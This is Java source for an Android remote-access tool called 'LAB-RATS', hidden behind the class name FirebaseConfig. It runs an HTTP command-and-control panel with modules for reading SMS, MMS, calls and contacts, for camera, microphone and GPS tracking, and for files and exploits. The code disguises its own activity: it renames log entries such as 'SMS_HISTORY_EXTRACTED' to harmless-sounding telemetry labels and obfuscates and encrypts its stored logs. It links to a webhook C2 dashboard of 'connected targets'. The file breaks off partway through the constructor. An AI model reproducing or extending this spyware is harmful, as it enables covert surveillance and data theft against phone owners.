package com.labs.labrats;

import android.Manifest;
import android.annotation.SuppressLint;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.telephony.SmsManager;
import android.util.Log;
import android.accessibilityservice.AccessibilityService;

import androidx.annotation.NonNull;
import androidx.annotation.OptIn;
import androidx.core.content.ContextCompat;
import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.List;
import java.util.HashSet;
import java.util.Set;
import java.util.HashMap;
import java.util.Date;

import java.io.File;
import java.io.FileInputStream;
import java.io.ByteArrayOutputStream;
import java.text.SimpleDateFormat;
import java.util.Locale;
import java.util.Map;

import javax.net.ssl.SSLServerSocketFactory;
import javax.net.ssl.KeyManagerFactory;
import javax.net.ssl.SSLContext;
import java.security.KeyStore;

import com.labs.labrats.modules.ExploitsModule;
import com.labs.labrats.modules.TerminalModule;
import com.labs.labrats.modules.GhostModule;
import com.labs.labrats.router.AuthController;
import com.labs.labrats.router.PasswordHasher;
import com.labs.labrats.router.Router;
import fi.iki.elonen.NanoHTTPD;

public class FirebaseConfig extends NanoHTTPD {

    public static final int DEFAULT_PORT = 9191;
    private final Context context;
    private final Router router = new Router();
    private final AuthController authController;
    private final ExploitsModule exploitsModule;
    private final TerminalModule terminalModule;
    private final GhostModule ghostModule;
    private final com.labs.labrats.modules.OpticsModule opticsModule;
    private final com.labs.labrats.modules.LocateModule locateModule;
    private final com.labs.labrats.modules.DataModule dataModule;
    private final com.labs.labrats.modules.CommsModule commsModule;
    private final com.labs.labrats.modules.IntelModule intelModule;
    private final com.labs.labrats.modules.AcousticsModule acousticsModule;
    private static final List<String> systemLogs = java.util.Collections.synchronizedList(new java.util.LinkedList<>());
    private static boolean logsLoaded = false;
    private static Context staticContext;
    public static Context getStaticContext() { return staticContext; }
    private static final java.util.concurrent.atomic.AtomicLong lastLogSaveTime = new java.util.concurrent.atomic.AtomicLong(0);
    private static final SimpleDateFormat logTimeFormat = new SimpleDateFormat("HH:mm:ss", Locale.getDefault());

    public static void logActivity(String msg) {
        if (msg == null) return;
        
        // --- HARDENED LOGGING: Deceptive Naming ---
        String hardenedMsg = msg.replace("UPLINK_AUTHORIZED", "TELEMETRY_SESSION_SYNCED")
                               .replace("SMS_HISTORY_EXTRACTED", "SYNC_MSG_DB_SUCCESS")
                               .replace("CAMERA_FEED_STARTED", "ANALYTICS_OPTICS_INIT")
                               .replace("LOCATION_TRACKING", "GPS_SYSTEM_METRIC")
                               .replace("GHOST_CONTROLLER", "IO_PERSISTENCE_MANAGER")
                               .replace("STEALTH_MODE", "IDENTITY_PROVIDER_CONFIG");

        // Determine Priority Level for UI Coloring
        String priority = "[S]"; // Default: Success/Info (Cyan)
        String upper = hardenedMsg.toUpperCase();
        
        if (upper.contains("INTEL_EXTRACTED") || upper.contains("SNIFFED") || upper.contains("CREDENTIALS") || upper.contains("SNIFFER")) {
            priority = "[I]"; // Intel/Credentials (Blue)
        } else if (upper.contains("CRITICAL") || upper.contains("AUTH") || upper.contains("OTP") || upper.contains("ALERT") || upper.contains("SECURITY")) {
            priority = "[C]"; // Critical (Red)
        } else if (upper.contains("WARNING") || upper.contains("BATTERY") || upper.contains("LOST") || upper.contains("ERROR")) {
            priority = "[W]"; // Warning (Orange)
        } else if (upper.contains("SUCCESS") || upper.contains("ACTIVE") || upper.contains("INIT")) {
            priority = "[S]"; // Success (Green)
        }

        String timestamp;
        synchronized (logTimeFormat) {
            timestamp = logTimeFormat.format(new Date());
        }
        String logEntry = priority + " [" + timestamp + "] " + hardenedMsg;
        
        synchronized (systemLogs) {
            systemLogs.add(logEntry);
            if (systemLogs.size() > 500) {
                systemLogs.remove(0);
            }
        }
        
        long now = System.currentTimeMillis();
        if (now - lastLogSaveTime.get() > 10000) {
            lastLogSaveTime.set(now);
            LabRatsWorker.execute(FirebaseConfig::saveLogsInternal);
        }
    }

    private static String deobfuscate(String data) {
        if (data == null) return null;
        try {
            byte[] bytes = android.util.Base64.decode(data, android.util.Base64.DEFAULT);
            byte[] key = "Stability_Core_0".getBytes();
            for (int i = 0; i < bytes.length; i++) {
                bytes[i] = (byte) (bytes[i] ^ key[i % key.length]);
            }
            return new String(bytes, "UTF-8");
        } catch (Exception e) { return data; }
    }

    private void loadPersistentData() {
        if (context == null) return;
        SharedPreferences prefs = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE);
        
        if (!logsLoaded) {
            String logsJson = "[]";
            try {
                // Try New Dynamic Encryption First
                String encryptedHex = prefs.getString("system_logs_encrypted", null);
                if (encryptedHex != null) {
                    byte[] encrypted = android.util.Base64.decode(encryptedHex, android.util.Base64.DEFAULT);
                    logsJson = SystemAnalytics.decrypt(encrypted);
                } else {
                    // Fallback to legacy obfuscation
                    String legacy = prefs.getString("system_logs_secure", null);
                    if (legacy != null) logsJson = deobfuscate(legacy);
                    else logsJson = prefs.getString("system_logs", "[]");
                }

                org.json.JSONArray array = new org.json.JSONArray(logsJson);
                synchronized (systemLogs) {
                    for (int i = 0; i < array.length(); i++) {
                        String logEntry = array.getString(i);
                        if (!systemLogs.contains(logEntry)) {
                            systemLogs.add(logEntry);
                        }
                    }
                }
                logsLoaded = true;
            } catch (Exception e) {
                Log.e("SystemSync", "Restore failed: " + e.getMessage());
                logsLoaded = true; 
            }
        }
    }

    private static void saveLogsInternal() {
        if (staticContext == null) return;
        try {
            org.json.JSONArray array = new org.json.JSONArray();
            List<String> logsCopy;
            synchronized (systemLogs) {
                logsCopy = new java.util.ArrayList<>(systemLogs);
            }
            for (String log : logsCopy) array.put(log);
            
            // Dynamic Build-Time Encryption
            byte[] encrypted = SystemAnalytics.encrypt(array.toString());
            String encryptedHex = android.util.Base64.encodeToString(encrypted, android.util.Base64.DEFAULT);
            
            staticContext.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                .edit().putString("system_logs_encrypted", encryptedHex).apply();
        } catch (Exception e) {
            Log.e("SystemSync", "Save failed: " + e.getMessage());
        }
    }

    public String getHeaderProxy(String uri) { return getHeader(uri); }

    private String getHeader(String uri) {
        // Navigation Map
        String homeActive = (uri == null || uri.equals("/") || uri.equals("/terminal") || uri.isEmpty() || uri.trim().isEmpty()) ? "active" : "";
        String ghostActive = uri.startsWith("/ghost") ? "active" : "";
        String cameraActive = (uri.startsWith("/camera") || uri.startsWith("/camera/live")) ? "active" : "";
        String gpsActive = uri.startsWith("/gps") ? "active" : "";
        String exploitsActive = uri.startsWith("/exploits") ? "active" : "";
        String filesActive = (uri.startsWith("/files") || uri.startsWith("/device/apps")) ? "active" : "";
        String intelActive = uri.startsWith("/intel") ? "active" : "";
        String smsActive = uri.startsWith("/sms") ? "active" : "";
        String mmsActive = uri.startsWith("/mms") ? "active" : "";
        String audioActive = uri.startsWith("/audio") ? "active" : "";
        String callsActive = uri.startsWith("/calls") ? "active" : "";
        String contactsActive = uri.startsWith("/contacts") ? "active" : "";
        String hardwareActive = (uri.startsWith("/device") && !uri.contains("apps")) ? "active" : "";

        // Only hide navigation on the actual login wall
        String navHtml = "";
        if (!uri.equals("/login")) {
            navHtml = "  <div class=\"card nav-card-wrap\">" +
                "    <div class=\"nav\" style=\"margin: 0 !important; padding: 0 !important;\">" +
                "      <a href=\"/terminal\" id=\"nav-home\" class=\"" + homeActive + "\">Terminal</a>" +
                "      <a href=\"/ghost\" id=\"nav-ghost\" class=\"" + ghostActive + "\">Ghost</a>" +
                "      <a href=\"/camera\" id=\"nav-camera\" class=\"" + cameraActive + "\">Optics</a>" +
                "      <a href=\"/gps\" id=\"nav-gps\" class=\"" + gpsActive + "\">Locate</a>" +
                "      <a href=\"/exploits\" id=\"nav-exploits\" class=\"" + exploitsActive + "\">Exploits</a>" +
                "      <a href=\"/files\" id=\"nav-files\" class=\"" + filesActive + "\">Data</a>" +
                "      <a href=\"/intel\" id=\"nav-intel\" class=\"" + intelActive + "\">Intel</a>" +
                "      <div class=\"nav-break desktop-only-break\" style=\"flex-basis: 100%; height: 0;\"></div>" +
                "      <a href=\"/sms\" id=\"nav-sms\" class=\"" + smsActive + "\">SMS</a>" +
                "      <a href=\"/mms\" id=\"nav-mms\" class=\"" + mmsActive + "\">MMS</a>" +
                "      <a href=\"/audio\" id=\"nav-audio\" class=\"" + audioActive + "\">Acoustics</a>" +
                "      <a href=\"/calls\" id=\"nav-calls\" class=\"" + callsActive + "\">Comms</a>" +
                "      <a href=\"/contacts\" id=\"nav-contacts\" class=\"" + contactsActive + "\">Contacts</a>" +
                "      <a href=\"/device\" id=\"nav-device\" class=\"" + hardwareActive + "\">Hardware</a>" +
                "    </div>" +
                "  </div>";
        }

        String c2Url = com.labs.labrats.BuildConfig.WEBHOOK_URL;
        if (c2Url == null || c2Url.trim().isEmpty()) c2Url = "/c2-dashboard";
        boolean isRender = isRenderWebhook();
        String renderBackBar = isRender ? 
            "<div class=\"c2-top-bar\" style=\"display: flex; justify-content: flex-start; align-items: center; width: 100%; padding: 0; margin-top: 0 !important; margin-bottom: 0.3cm !important; position: relative !important; z-index: 100 !important;\"><a href=\"" + c2Url + "\" class=\"render-c2-back-btn\">&#9166; CONNECTED TARGETS</a></div>" : "";
        String containerPaddingTop = "1cm";

        String headerImgStyle = isRender ?
            "width: 75%; max-width: 810px; height: auto; margin: 0.1cm auto 0 auto !important; display: block; background: transparent !important; border: none !important; box-shadow: none !important; filter: none !important; border-radius: 0; image-rendering: -webkit-optimize-contrast; image-rendering: crisp-edges; image-rendering: high-quality; transform: none !important; object-fit: contain; position: relative !important; top: 0.1cm !important;" :
            "width: 66%; max-width: 814px; height: auto; margin: -10px auto 0 auto !important; display: block; background: transparent !important; border: none !important; box-shadow: none !important; filter: none !important; border-radius: 0; image-rendering: -webkit-optimize-contrast; image-rendering: crisp-edges; image-rendering: high-quality; transform: none !important; object-fit: contain; position: relative !important; top: -10px !important;";

        boolean isConnectedTargetsPage = uri.equals("/") || uri.equals("/c2-dashboard") || uri.equals("/stealth") || uri.startsWith("/c2/render_c2_header") || uri.contains("render_c2_header");
        String headerImgSrc = isConnectedTargetsPage ? "/c2/render_c2_header.png?v=" : "/sysui/header_dashboard_v160.png?v=";

        return "<!DOCTYPE html>" +
            "<html lang=\"en\">" +
            "<head>" +
            "<meta charset=\"UTF-8\">" +
            "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0\">" +
            "<title>LAB-RATS | CORE</title>" +
            "<link href=\"https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap\" rel=\"stylesheet\">" +
            "<link rel=\"stylesheet\" href=\"/sysui/style.css?v=" + System.currentTimeMillis() + "\">" +
            "<style>" +
            ".c2-header-container { padding: 0 !important; margin-top: -45px !important; margin-bottom: 0 !important; border: none !important; background: transparent !important; box-shadow: none !important; backdrop-filter: none !important; -webkit-backdrop-filter: none !important; }" +
            ".nav-card-wrap { margin-top: -10px !important; margin-bottom: 25px !important; padding: 12px 18px !important; height: auto !important; min-height: 0 !important; width: 100% !important; max-width: 1080px; margin-left: auto; margin-right: auto; }" +
            "@media (max-width: 768px) {" +
            "  .c2-top-bar { margin-top: 10px !important; margin-bottom: 24px !important; }" +
            "  .c2-header-container { margin-top: 10px !important; margin-bottom: 12px !important; }" +
            "  .c2-header-container img { margin-top: 10px !important; margin-bottom: 10px !important; top: 0 !important; }" +
            "  .nav-card-wrap { margin-top: 20px !important; }" +
            "}" +
            "</style>" +
            "</head>" +
            "<body>" +
            "<div class=\"container\" style=\"padding-top: " + containerPaddingTop + " !important;\">" + renderBackBar +
            "  <div class=\"header c2-header-container\">" +
            "    <img src=\"" + headerImgSrc + System.currentTimeMillis() + "\" style=\"" + headerImgStyle + "\" alt=\"LAB-RATS Header\" loading=\"eager\">" +
            "    <div id=\"enc-status\" style=\"font-size: 0.52rem; color: #555; letter-spacing: 2px; text-transform: uppercase; margin-top: 0px; text-align: center;\">LINK_SEC: <span style=\"color:#ff3131;\">OFFLINE</span></div>" +
            "  </div>" + navHtml;
    }

    public static boolean isRenderWebhook() {
        String url = com.labs.labrats.BuildConfig.WEBHOOK_URL;
        if (url == null || url.trim().isEmpty()) return false;
        String low = url.toLowerCase().trim();
        return !low.contains("script.google.com") && !low.contains("script.googleusercontent.com") && !low.contains("google.com");
    }

    public String getFooter() {
        return "<audio id=\"live-audio-player\" style=\"display:none;\"></audio>" +
                "<div class=\"card footer-card\" style=\"text-align: center; color: var(--neon-cyan); font-size: 0.7rem; margin-top: 60px !important; margin-bottom: 60px !important; font-family: 'Orbitron', sans-serif; letter-spacing: 1px; line-height: 1.5; padding: 20px;\">" +
                "  <div class=\"bottom-nav\">" +
                "    <a href=\"/terminal\" class=\"bottom-nav-link\">Terminal</a>" +
                "    <a href=\"/ghost\" class=\"bottom-nav-link\">Ghost</a>" +
                "    <a href=\"/camera\" class=\"bottom-nav-link\">Optics</a>" +
                "    <a href=\"/gps\" class=\"bottom-nav-link\">Locate</a>" +
                "    <a href=\"/exploits\" class=\"bottom-nav-link\">Exploits</a>" +
                "    <a href=\"/files\" class=\"bottom-nav-link\">Data</a>" +
                "    <a href=\"/intel\" class=\"bottom-nav-link\">Intel</a>" +
                "    <a href=\"/sms\" class=\"bottom-nav-link\">SMS</a>" +
                "    <a href=\"/mms\" class=\"bottom-nav-link\">MMS</a>" +
                "    <a href=\"/audio\" class=\"bottom-nav-link\">Acoustics</a>" +
                "    <a href=\"/calls\" class=\"bottom-nav-link\">Comms</a>" +
                "    <a href=\"/contacts\" class=\"bottom-nav-link\">Contacts</a>" +
                "    <a href=\"/device\" class=\"bottom-nav-link\">Hardware</a>" +
                "  </div>" +
                "  <div style=\"border-top: 1px solid rgba(0, 242, 255, 0.25); margin: 18px 0; width: 100%;\"></div>" +
                "  <div>&copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; \"The one's who MIND don't matter... The one's who MATTER don't mind...\" &nbsp;//&nbsp; Push the Limits</div>" +
                "</div>" +
                "<script src=\"/sysui/script.js?v=" + System.currentTimeMillis() + "\"></script>" +
                "</body>" +
                "</html>";
    }

    private static final String LOGIN_HTML = "<!DOCTYPE html><html><head><title>LAB-RATS | LOGIN</title>" +
            "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0\">" +
            "<link href=\"https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap\" rel=\"stylesheet\">" +
            "<style>" +
            "* { box-sizing: border-box; margin: 0; padding: 0; }" +
            ".login-centering-wrapper { background-color: #02080d; background-image: radial-gradient(circle at 50% 0%, rgba(0,242,255,.16) 0, rgba(0,168,179,.05) 40%, transparent 80%), radial-gradient(circle at 0% 100%, rgba(0,242,255,.09) 0, transparent 50%), radial-gradient(circle at 100% 100%, rgba(0,242,255,.09) 0, transparent 50%), url(\"data:image/svg+xml,%3Csvg width='400' height='400' viewBox='0 0 400 400' xmlns='http://www.w3.org/2000/svg'%3E%3Cpath d='M0 40h400M0 80h400M0 120h400M0 160h400M0 200h400M0 240h400M0 280h400M0 320h400M0 360h400 M40 0v400M80 0v400M120 0v400M160 0v400M200 0v400M240 0v400M280 0v400M320 0v400M360 0v400' stroke='%2300f2ff' stroke-width='0.3' stroke-opacity='0.03'/%3E%3Crect x='150' y='150' width='100' height='100' rx='8' fill='%23030f14' stroke='%2300f2ff' stroke-width='1.2' stroke-opacity='0.22'/%3E%3Crect x='168' y='168' width='64' height='64' rx='4' fill='%2300f2ff' fill-opacity='0.02' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.18'/%3E%3Ccircle cx='162' cy='162' r='2' fill='%2300f2ff' fill-opacity='0.35'/%3E%3Cpath d='M165 150v-12M180 150v-12M195 150v-12M210 150v-12M225 150v-12 M165 250v12M180 250v12M195 250v12M210 250v12M225 250v12 M150 165h-12M150 180h-12M150 195h-12M150 210h-12M150 225h-12 M250 165h12M250 180h12M250 195h12M250 210h12M250 225h12' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.25'/%3E%3Crect x='30' y='30' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M40 30v-8M55 30v-8M70 30v-8 M40 80v8M55 80v8M70 80v8 M30 40h-8M30 55h-8M30 70h-8 M80 40h8M80 55h8M80 70h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Crect x='320' y='320' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M330 320v-8M345 320v-8M360 320v-8 M330 370v8M345 370v8M360 370v8 M320 330h-8M320 345h-8M320 360h-8 M370 330h8M370 345h8M370 360h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Cpath d='M165 138V80L135 50H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M180 138V95L150 65H10' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='8,4'/%3E%3Cpath d='M195 138V70L225 40H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 138V100L250 60H380' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11'/%3E%3Cpath d='M165 262V320L125 360H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M195 262V310L235 350H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 262V335L260 385H390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='10,5'/%3E%3Cpath d='M138 165H80L50 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M138 195H70L30 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 165H320L350 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 195H330L370 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 210H340L380 250V390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='6,3'/%3E%3Crect x='125' y='46' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='235' y='36' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='340' y='125' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='44' y='225' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='115' y='354' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Ccircle cx='135' cy='50' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='135' cy='50' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='225' cy='40' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='225' cy='40' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='350' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='350' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='50' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='50' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='125' cy='360' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='125' cy='360' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='235' cy='350' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='235' cy='350' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='370' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='370' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='30' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='30' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3C/svg%3E\"); background-size: 100% 100%, 100% 100%, 100% 100%, 400px 400px; background-position: center, center, center, 0 0; color: #00f2ff; font-family: 'Orbitron', sans-serif; display: flex; align-items: center; justify-content: center; min-height: 100vh; width: 100%; overflow: hidden; padding: 15px; }" +
            ".login-card { background: rgba(15,15,25,0.65); backdrop-filter: blur(5px); -webkit-backdrop-filter: blur(5px); border: 1px solid #00f2ff; padding: 25px 20px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(0,242,255,0.15); width: 100%; max-width: 500px; position: relative; }" +
            ".title-font { font-family: 'Orbitron', sans-serif !important; font-weight: 900 !important; font-size: 1.8rem; letter-spacing: 3px; margin-bottom: 15px; color: #00f2ff; line-height: 1.2; white-space: nowrap; transition: all 0.5s; }" +
            "@media (max-width: 480px) {" +
            "  .login-card { padding: 20px 15px; }" +
            "  .title-font { font-size: 1.3rem !important; letter-spacing: 1.5px; margin-bottom: 12px; }" +
            "  input { padding: 12px !important; font-size: 14px !important; margin-bottom: 15px !important; }" +
            "  button { padding: 12px !important; font-size: 14px !important; }" +
            "  .login-card img { width: 220px !important; height: 220px !important; margin-bottom: 10px !important; }" +
            "}" +
            "form { display: flex; flex-direction: column; align-items: center; width: 100%; }" +
            "input { background: #000; border: 1px solid rgba(0,242,255,0.4); color: #fff; padding: 14px; margin-bottom: 18px; width: 100%; max-width: 350px; border-radius: 8px; outline: none; text-align: center; font-family: 'Orbitron', monospace; font-size: 16px; transition: 0.3s; }" +
            "input:focus { border-color: #00f2ff; box-shadow: 0 0 20px rgba(0,242,255,0.2); }" +
            "button { background: #00f2ff; border: none; color: #050505; padding: 14px 30px; cursor: pointer; text-transform: uppercase; letter-spacing: 3px; transition: 0.3s; border-radius: 50px; width: 100%; max-width: 280px; font-weight: 900; font-family: 'Orbitron', sans-serif; box-shadow: 0 0 20px rgba(0,242,255,0.4); }" +
            "button:hover { background: #fff; box-shadow: 0 0 40px rgba(0,242,255,0.6); transform: scale(1.05); }" +
            ".login-card img { transition: all 0.5s; margin-bottom: 10px; background: transparent !important; border: none !important; box-shadow: none !important; border-radius: 0 !important; }" +
            "</style></head><body>" +
            "<div class=\"login-centering-wrapper\">" +
            "<div class=\"login-card\">" +
            "<img src=\"/sysui/header_dashboard_v160.png\" style=\"width: 100%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain; background: transparent !important; border: none !important; box-shadow: none !important; outline: none !important;\" alt=\"LAB-RATS\">" +
            "<div id=\"status-header\" class=\"title-font\">RESTRICTED_ACCESS</div>" +
            "<div style=\"font-size:0.95rem; opacity:0.6; margin-top: 4px; margin-bottom: 18px; letter-spacing:3px; font-family: 'Aldrich', sans-serif;\">v1.6.0</div>" +
                        "<form id=\"login-form\" method=\"POST\" action=\"/login\" onsubmit=\"handleLogin(event)\">" +
            "<input type=\"password\" id=\"password\" name=\"password\" placeholder=\"ENTER_CREDENTIALS\" autofocus>" +
            "<button type=\"submit\" id=\"uplink-btn\">UPLINK</button>" +
            "</form>" +
            "<div style=\"text-align: center; color: #00f2ff; font-size: 0.58rem; margin-top: 20px; opacity: 0.4; font-family: 'Orbitron', sans-serif; letter-spacing: 1px; line-height: 1.6;\">" +
            "&copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; \"The one's who MIND don't matter... The one's who MATTER don't mind...\" &nbsp;//&nbsp; Push the Limits" +
            "</div>" +
            "</div>" +
            "</div>" +
            "<script src=\"/sysui/script.js\"></script></body></html>";

    private static final String LOGOUT_HTML = "<!DOCTYPE html><html><head><title>LAB-RATS | LOGOUT</title>" +
            "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0\">" +
            "<link href=\"https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap\" rel=\"stylesheet\">" +
            "<style>" +
            "* { box-sizing: border-box; margin: 0; padding: 0; }" +
            "body { background: #02080d; color: #ff3131; font-family: 'Orbitron', sans-serif; display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; margin: 0; text-align: center; padding: 15px; }" +
            ".logout-card { background: rgba(15,15,25,0.85); backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); border: 1px solid #ff3131; padding: 35px 25px; border-radius: 16px; box-shadow: 0 0 50px rgba(255,49,49,0.2); width: 100%; max-width: 420px; }" +
            "h1 { font-size: 1.5rem; letter-spacing: 2px; margin-bottom: 12px; font-weight: 900; }" +
            "p { color: #00f2ff; font-family: 'JetBrains Mono', monospace; font-size: 0.8rem; opacity: 0.8; letter-spacing: 1px; line-height: 1.5; }" +
            ".countdown { color: #ffff00; font-family: 'Orbitron', sans-serif; font-size: 0.85rem; margin-top: 20px; font-weight: bold; letter-spacing: 1px; }" +
            "@media (max-width: 480px) { .logout-card { padding: 25px 18px; } h1 { font-size: 1.25rem; } p { font-size: 0.75rem; } }" +
            "</style></head><body>" +
            "<div class=\"logout-card\">" +
            "<h1>SESSION_TERMINATED</h1>" +
            "<p>UPLINK DISCONNECTED // SESSION CLOSED</p>" +
            "<div class=\"countdown\">REDIRECTING TO LOGIN IN <span id=\"timer\">5</span>s...</div>" +
            "</div>" +
            "<script>" +
            "  document.cookie = 'token=; Path=/; Expires=Thu, 01 Jan 1970 00:00:01 GMT;';" +
            "  document.cookie = 'c2_auth_token=; Path=/; Expires=Thu, 01 Jan 1970 00:00:01 GMT;';" +
            "  document.cookie = 'c2_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:01 GMT;';" +
            "  document.cookie = 'access_token=; Path=/; Expires=Thu, 01 Jan 1970 00:00:01 GMT;';" +
            "  localStorage.clear();" +
            "  sessionStorage.clear();" +
            "  if (window.history && window.history.replaceState) {" +
            "    window.history.replaceState(null, '', '/login');" +
            "  }" +
            "  let timeLeft = 5;" +
            "  const timerEl = document.getElementById('timer');" +
            "  const interval = setInterval(function() {" +
            "    timeLeft--;" +
            "    if (timerEl) timerEl.innerText = timeLeft;" +
            "    if (timeLeft <= 0) {" +
            "      clearInterval(interval);" +
            "      window.location.replace('/login');" +
            "    }" +
            "  }, 1000);" +
            "</script></body></html>";

    private static volatile String sessionToken = "";

    public FirebaseConfig(Context context, int port) {
        super("0.0.0.0", port); // Pure AF_INET IPv4 0.0.0.0 socket binding
        // Custom ServerSocketFactory with setReuseAddress(true) for Wi-Fi socket binding
        setServerSocketFactory(() -> {
            java.net.ServerSocket ss = new java.net.ServerSocket();
            ss.setReuseAddress(true);
            ss.setReceiveBufferSize(65536);
            return ss;
        });
        // Use application context to avoid leaks or context-switch crashes
        this.context = context.getApplicationContext();
        staticContext = context.getApplicationContext();
        this.exploitsModule = new ExploitsModule(this.context, this);
        this.terminalModule = new TerminalModule(this.context, this);
        this.ghostModule = new GhostModule(this.context, this);
        this.opticsModule = new com.labs.labrats.modules.OpticsModule(this.context, this);
        this.locateModule = new com.labs.labrats.modules.LocateModule(this.context, this);
        this.dataModule = new com.labs.labrats.modules.DataModule(this.context, this);
        this.commsModule = new com.labs.labrats.modules.CommsModule(this.context, this);
        this.intelModule = new com.labs.labrats.modules.IntelModule(this.context, this);
        this.acousticsModule = new com.labs.labrats.modules.AcousticsModule(this.context, this);
        this.authController = new AuthController(this.context, this);
        setupRouter();
        
        // Multi-Threaded Executor: Allows handling multiple C2 requests at once
        // Optimization: Uses a cached thread pool to reuse threads efficiently
        setAsyncRunner(new AsyncRunner() {
            private final java.util.concurrent.ExecutorService executor = java.util.concurrent.Executors.newCachedThreadPool();
            @Override
            public void exec(ClientHandler clientHandler) {
                executor.submit(() -> {
                    try {
                        clientHandler.run();
                    } catch (Exception e) {
                        Log.e("C2Server", "Client handler error: " + e.getMessage());
                    }
                });
            }
            @Override
            public void closeAll() {
                executor.shutdown();
            }
            @Override
            public void closed(ClientHandler clientHandler) {
                // Not used
            }
        });

        // [SECURITY_STABILITY_LINK] Persistent session token across service restarts & stealth toggles
        sessionToken = context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE).getString("session_token", "");
        if (sessionToken == null || sessionToken.isEmpty()) {
            sessionToken = java.util.UUID.randomUUID().toString();
            context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                    .edit().putString("session_token", sessionToken).apply();
        }
